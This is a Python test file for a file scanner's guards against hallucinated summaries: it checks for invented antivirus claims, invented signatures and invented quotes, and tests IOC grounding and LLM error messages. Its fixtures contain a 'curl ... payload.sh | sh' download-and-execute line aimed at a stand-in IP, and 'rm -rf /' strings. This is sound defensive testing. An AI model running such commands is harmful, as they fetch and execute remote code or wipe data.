"""Checks on the anti-hallucination guards and the LLM error mapping.

No model and no network: every one of these is pure logic over fixed inputs.
Run with:  .venv/bin/python eval/test_grounding.py
"""
from __future__ import annotations

import os
import sys
import tempfile

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
os.environ.setdefault("SCANNER_DB_PATH", os.path.join(tempfile.mkdtemp(), "t.db"))

import config, llm, scan  # noqa: E402

PASSED = 0
FAILED: list[str] = []


def check(name: str, cond: bool, detail: str = "") -> None:
    global PASSED
    if cond:
        PASSED += 1
    else:
        FAILED.append(f"{name}{' — ' + detail if detail else ''}")


# ---------------------------------------------------------------- _asserts

AV = scan._AV_CLAIM
SIGNED = scan._SIGNED_CLAIM

check("positive antivirus claim is caught",
      scan._asserts("The antivirus scanned it and found nothing.", AV))
check("negated antivirus claim is allowed",
      not scan._asserts("No antivirus is installed, so none ran.", AV))
check("'did not' negation is allowed",
      not scan._asserts("An antivirus did not check this file.", AV))
check("negation does not leak across sentences",
      scan._asserts("It is not signed. The antivirus flagged it.", AV),
      "a negation in the previous sentence must not excuse the next one")
check("positive signing claim is caught",
      scan._asserts("It is signed by Apple.", SIGNED))
check("'not code-signed' is allowed",
      not scan._asserts("It is not code-signed.", SIGNED))
check("'unsigned' does not trip the signing pattern",
      not scan._asserts("The binary is unsigned.", SIGNED))


# ------------------------------------------------- _overview_violations

BENIGN_FACTS = {
    "verdict": "BENIGN",
    "clam_ran": True,
    "signed": True,
    "evidence_text": "Code signature: trust=apple; signed by Software Signing\ncurl_pipe_shell",
}
BARE_FACTS = {
    "verdict": "SUSPICIOUS",
    "clam_ran": False,
    "signed": False,
    "evidence_text": "File type: Bourne-Again shell script\ncurl_pipe_shell",
}

check("a truthful summary passes",
      scan._overview_violations(
          "This is a signed Apple binary. The antivirus ran and found no match. "
          "Nothing of concern was found.", BENIGN_FACTS) == [])

v = scan._overview_violations("An antivirus scanned the file and found nothing.", BARE_FACTS)
check("invented antivirus is rejected", any("ClamAV did not run" in x for x in v), str(v))

v = scan._overview_violations("The file is signed by Acme Corp.", BARE_FACTS)
check("invented signature is rejected", any("calls the file signed" in x for x in v), str(v))

v = scan._overview_violations("Nothing of concern was found here.", BARE_FACTS)
check("calling a suspicious file clean is rejected",
      any("verdict is SUSPICIOUS" in x for x in v), str(v))

v = scan._overview_violations("It runs 'rm -rf /home/you' at startup.", BARE_FACTS)
check("a quote absent from the evidence is rejected",
      any("not in the evidence" in x for x in v), str(v))

v = scan._overview_violations("The signal 'curl_pipe_shell' was raised.", BARE_FACTS)
check("a quote present in the evidence is accepted", v == [], str(v))

check("empty output is rejected", scan._overview_violations("", BARE_FACTS) != [])

# Contractions must not read as quote delimiters. A real draft was rejected
# twice because "isn't verified ... the scanner didn't" parsed as one quote.
CONTRACTED = (
    "The file isn't verified by a trusted source. The scanner didn't find "
    "anything that looks harmful."
)
check("contractions are not treated as quotes",
      scan._extract_prose_quotes(CONTRACTED) == [],
      str(scan._extract_prose_quotes(CONTRACTED)))
check("a draft full of contractions is accepted",
      scan._overview_violations(CONTRACTED, BARE_FACTS) == [],
      str(scan._overview_violations(CONTRACTED, BARE_FACTS)))
check("double quotes are still extracted",
      scan._extract_prose_quotes('It runs "rm -rf /" at boot.') == ["rm -rf /"])
check("standalone single quotes are still extracted",
      scan._extract_prose_quotes("The signal 'curl_pipe_shell' fired.") == ["curl_pipe_shell"])
check("an invented double-quoted string is still rejected",
      scan._overview_violations('It runs "rm -rf /home/you" at startup.', BARE_FACTS) != [])


# -------------------------------------------------------------- _ground_iocs

EVIDENCE = (
    "strings output:\n"
    "curl http://203.0.113.9/payload.sh | sh\n"
    "AKIAIOSFODNN7EXAMPLE\n"
)

kept, dropped = scan._ground_iocs(
    [
        "Downloads from http://203.0.113.9/payload.sh and pipes it to a shell",
        "Contains the key AKIAIOSFODNN7EXAMPLE",
        "Shows suspicious network activity",
        "Possible data exfiltration",
        "Reaches out to 198.51.100.4",
    ],
    EVIDENCE,
)
check("a URL present in the evidence is kept", any("203.0.113.9/payload.sh" in k for k in kept), str(kept))
check("a key present in the evidence is kept", any("AKIAIOSFODNN7EXAMPLE" in k for k in kept), str(kept))
check("a vague claim is dropped", "Shows suspicious network activity" in dropped, str(dropped))
check("a second vague claim is dropped", "Possible data exfiltration" in dropped, str(dropped))
check("an IP absent from the evidence is dropped",
      "Reaches out to 198.51.100.4" in dropped, str(dropped))
check("grounding splits every IOC", len(kept) + len(dropped) == 5)

kept, dropped = scan._ground_iocs([], EVIDENCE)
check("no IOCs is not an error", kept == [] and dropped == [])


# ------------------------------------------------- deterministic_overview

def tri(trust="unsigned", signals=None, authorities=None):
    return {
        "triage": {
            "file_type": "Mach-O 64-bit executable arm64",
            "size": 154_000,
            "entropy": 3.1,
            "signature": {"trust": trust, "authorities": authorities or [], "team_id": None},
            "signals": signals or [],
        },
        "checks": [],
    }


NO_AV = "No antivirus is installed, so only the scanner's own known-bad hash list was checked, and it did not match."

text = scan.deterministic_overview("/bin/ls", "BENIGN", "", tri("apple"), NO_AV)
check("fallback names the file", text.startswith("ls is"), text)
check("fallback reports the Apple signature", "verified Apple platform signature" in text, text)
check("fallback does not claim an antivirus ran",
      not scan._asserts(text, AV), text)
check("fallback says nothing of concern for a benign file",
      "Nothing of concern was found." in text, text)
check("fallback reports size", "150.4 KB" in text, text)

text = scan.deterministic_overview("/tmp/x.sh", "MALICIOUS", "known-bad hash", tri("unsigned"), NO_AV)
check("fallback reports an unsigned file", "It is not code-signed." in text, text)
check("fallback carries the verdict note", "known-bad hash" in text, text)
check("fallback never calls a malicious file clean",
      not scan._asserts(text, scan._CLEAN_CLAIM), text)

sig = [{"id": "curl_pipe_shell", "severity": "high", "description": "d", "evidence": ["e"]}]
text = scan.deterministic_overview("/tmp/x.sh", "SUSPICIOUS", "", tri("invalid_signature", sig), NO_AV)
check("fallback reports an invalid signature", "does not verify" in text, text)
check("fallback names the first signal", "curl pipe shell" in text, text)
check("fallback counts signals", "raised 1 signal," in text, text)

# every fallback must survive its own violation check
for verdict, trust in [("BENIGN", "apple"), ("SUSPICIOUS", "unsigned"), ("MALICIOUS", "adhoc")]:
    t = scan.deterministic_overview("/tmp/f", verdict, "", tri(trust), NO_AV)
    facts = {
        "verdict": verdict,
        "clam_ran": False,
        "signed": trust not in ("unsigned", "invalid_signature"),
        "evidence_text": t,
    }
    check(f"fallback for {verdict}/{trust} passes its own check",
          scan._overview_violations(t, facts) == [],
          str(scan._overview_violations(t, facts)))


# ------------------------------------------------------------ error mapping

check("timeout maps to a waiting message",
      "did not answer within" in llm._llm_error_text(TimeoutError("timed out")))
check("connection refused names ollama serve",
      "ollama serve" in llm._llm_error_text(ConnectionRefusedError("connection refused")))
check("missing model names the pull command",
      f"ollama pull {config.MODEL}" in llm._llm_error_text(RuntimeError("model not found")))
check("anything else is still reported",
      "ValueError" in llm._llm_error_text(ValueError("boom")))


class _Boom:
    def chat(self, **kw):
        raise ConnectionRefusedError("connection refused")


try:
    llm._chat(_Boom(), [{"role": "user", "content": "x"}])
    check("_chat converts transport failures", False, "no exception raised")
except llm.LLMUnavailable as e:
    check("_chat converts transport failures", "ollama serve" in str(e), str(e))
except Exception as e:  # noqa: BLE001
    check("_chat converts transport failures", False, f"raised {type(e).__name__}")


# ---------------------------------------------------------------- report

print(f"\n{PASSED} passed, {len(FAILED)} failed")
for f in FAILED:
    print("  FAIL:", f)
sys.exit(1 if FAILED else 0)
